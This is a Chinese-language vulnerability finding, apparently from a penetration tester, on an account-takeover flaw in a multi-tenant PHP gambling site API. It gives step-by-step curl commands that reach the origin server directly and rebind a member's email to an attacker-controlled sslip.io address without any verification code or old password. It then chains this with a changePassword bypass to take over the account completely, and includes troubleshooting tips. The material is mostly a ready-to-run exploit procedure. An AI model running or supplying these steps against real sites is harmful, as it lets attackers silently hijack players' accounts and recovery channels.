# /users/changeEmail 免验证码 / 免旧口令换绑邮箱

## 适用面与前置条件

- 目标：`POST /api/v1/index.php` + `application/x-www-form-urlencoded` 的 `module=` 参数路由多租户 PHP 博彩网关，
  会员面 `/users/*` 组（响应统一 `{"status":"SUCCESS","data":...,"timestamp":...,"runTime":...}`）。
- 需要：一个**有效会员会话** —— `accessId` + `accessToken`，两者都作为 **form body 参数**传，不走 Cookie / Authorization 头。
  自建账号路径见同族条目「EmailRegister=1 租户邮箱注册链」（sslip.io 隐式 MX 收真码后建号）。
- **最容易踩的坑**：`module` 路由按 Host 分租户，API Host 往往不是站点主域，而是 SPA 内联 `var CONFIG` 里给出的
  另一个域。Host/SNI 不对会得到 108B `{"message":"Invalid Action!"}` 或整站 404 —— 这是最常见的假阴性，不要据此判"接口不存在"。
- 全程直连源站，串行 ≥2.4s、零并发：
  `curl -sk --noproxy '*' --resolve <API_HOST>:443:<ORIGIN_IP>`

## 复现步骤（三发判定）

```bash
BASE=https://<API_HOST>          # 该 merchantId 的 module 路由 API Host
IP=<ORIGIN_IP>
R="--resolve ${BASE#https://}:443:$IP"
MID=<merchantId>
AID=<accessId>
TOK=<accessToken>
U="${BASE}/api/v1/index.php"
```

### 0) 信道自检（先排除被墙/被前置拦）

```bash
# 坏 module → 期望 200 / 108B {"message":"Invalid Action!"}（证明路由层可达）
curl -sk --noproxy '*' $R -X POST "$U" --data "module=/zzqxnope/zzqxnope&merchantId=$MID"
# 无 token → 期望 200 / 108B {"message":"Invalid Access!"}（证明鉴权层在工作）
curl -sk --noproxy '*' $R -X POST "$U" --data "module=/users/getCredit&merchantId=$MID&accessId=$AID"
```

两种"坏"基线都能拿到预期的 108B，才说明响应不是被网络/边缘层制造的假象。

### 1) 基线：记录改动前的 profile

```bash
curl -sk --noproxy '*' $R -X POST "$U" \
  --data "module=/users/syncData&merchantId=$MID&accessId=$AID&accessToken=$TOK" \
  -o before.json -w '%{http_code} %{size_download}\n'
# 期望 200 / 约 15KB SUCCESS
# 记下 data.cacheData.playerEmail，以及 name / mobile / wallet[] / cash / bonus[] 全文
```

### 2) 一键换绑

```bash
curl -sk --noproxy '*' $R -X POST "$U" \
  --data "module=/users/changeEmail&merchantId=$MID&accessId=$AID&accessToken=$TOK&email=<user>@<ATTACKER_IP>.sslip.io" \
  -w '\n[%{http_code} %{size_download}]\n'
# 期望 200 / 85B {"status":"SUCCESS","data":null}
```

关键点：请求里**没有** `verificationCode`、**没有** `opassword`，也**没有**先调 `module=/users/getVerificationCode` 发过码。
即"验证码校验"和"旧标识二次确认"两道门在这个 module 上根本不存在，而不是被绕过。

### 3) 复核：真实落库且只有该字段变化

```bash
curl -sk --noproxy '*' $R -X POST "$U" \
  --data "module=/users/syncData&merchantId=$MID&accessId=$AID&accessToken=$TOK" \
  -o after.json -w '%{http_code} %{size_download}\n'
diff <(jq -S . before.json) <(jq -S . after.json)
# 期望唯一差异：data.cacheData.playerEmail 由旧值变为新提交的地址
```

## 判据（三条同时成立才算打通）

1. `changeEmail` 回 `200 / 85B {"status":"SUCCESS","data":null}`；
2. 前后 `syncData` 逐字段 diff，**唯一**变化是 `data.cacheData.playerEmail`；
3. 其余 `name` / `mobile` / `wallet[]` / `cash` / `bonus[]` 逐字不变（排除"接口回 SUCCESS 但没落库"和"顺带改了别的东西"）。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| `200 / 108B {"message":"Invalid Action!"}` | Host/SNI 用错（应与该 merchantId 的 API Host 一致）；或 module 名拼错 |
| `200 / 108B {"message":"Invalid Access!"}` | 缺 `accessToken`；或 `accessId` 与 `accessToken` 不属于同一会话（跨账号拼装必失败） |
| 只带 `accessId` 不带 token | 同样 108B `Invalid Access!` ⇒ 该面**需要有效会话**，不是匿名洞 |
| `changeMobile` 回 108B `Invalid Access!` | 本租户上该 module 对会员会话不可用（角色门挡住或未装载）。**不要用 changeMobile 的结果推断 changeEmail** —— 同一 `/users/*` 组里每个 module 的门是独立实现的 |
| `resetPassword` 三形态全被拒（mobile / email 各形态） | 停在参数/验证码校验层，未见成功分支 —— 属未打通路线，别当已通 |

## 影响面与关联

- 邮箱通常是**登录标识**与**找回口令的收件方**。免校验换绑 ⇒ 把账号的恢复信道静默挪到攻击者控制的邮箱。
- 与同族 `/users/changePassword`（`opassword` 传空串/省略键即短路旧口令校验）组合，持会话即可完成
  「改密 + 换邮箱」的完整接管链，且被改的一方收不到任何确认。
- **同时绕过了注册链上实际生效的一次性邮箱域黑名单**：同一个 `sslip.io` 隐式 MX 域在注册链需要先收真码才放行，
  而 `changeEmail` 完全没有这道闸 —— 说明黑名单只挂载在注册链，未挂载到换绑链。
- `changeName` 同为免校验写面（85B SUCCESS 且真实落库），可作同接口族的对照样本。

## 未测边界（如实登记，不要当成已否证）

- 未做**跨账号对照**：B 的 token + A 的 accessId 在 `changePassword` 上实测回 108B `Invalid Access!`
  （说明 accessId/token 需配对），但 `changeEmail` 的同类对照本轮未发。
- 未测换绑后能否用新邮箱走 `resetPassword` 自助重置口令（该链三形态均在参数校验层被拒）。
- 未测该 module 是否有频控/审计（本轮串行少量请求，未压）。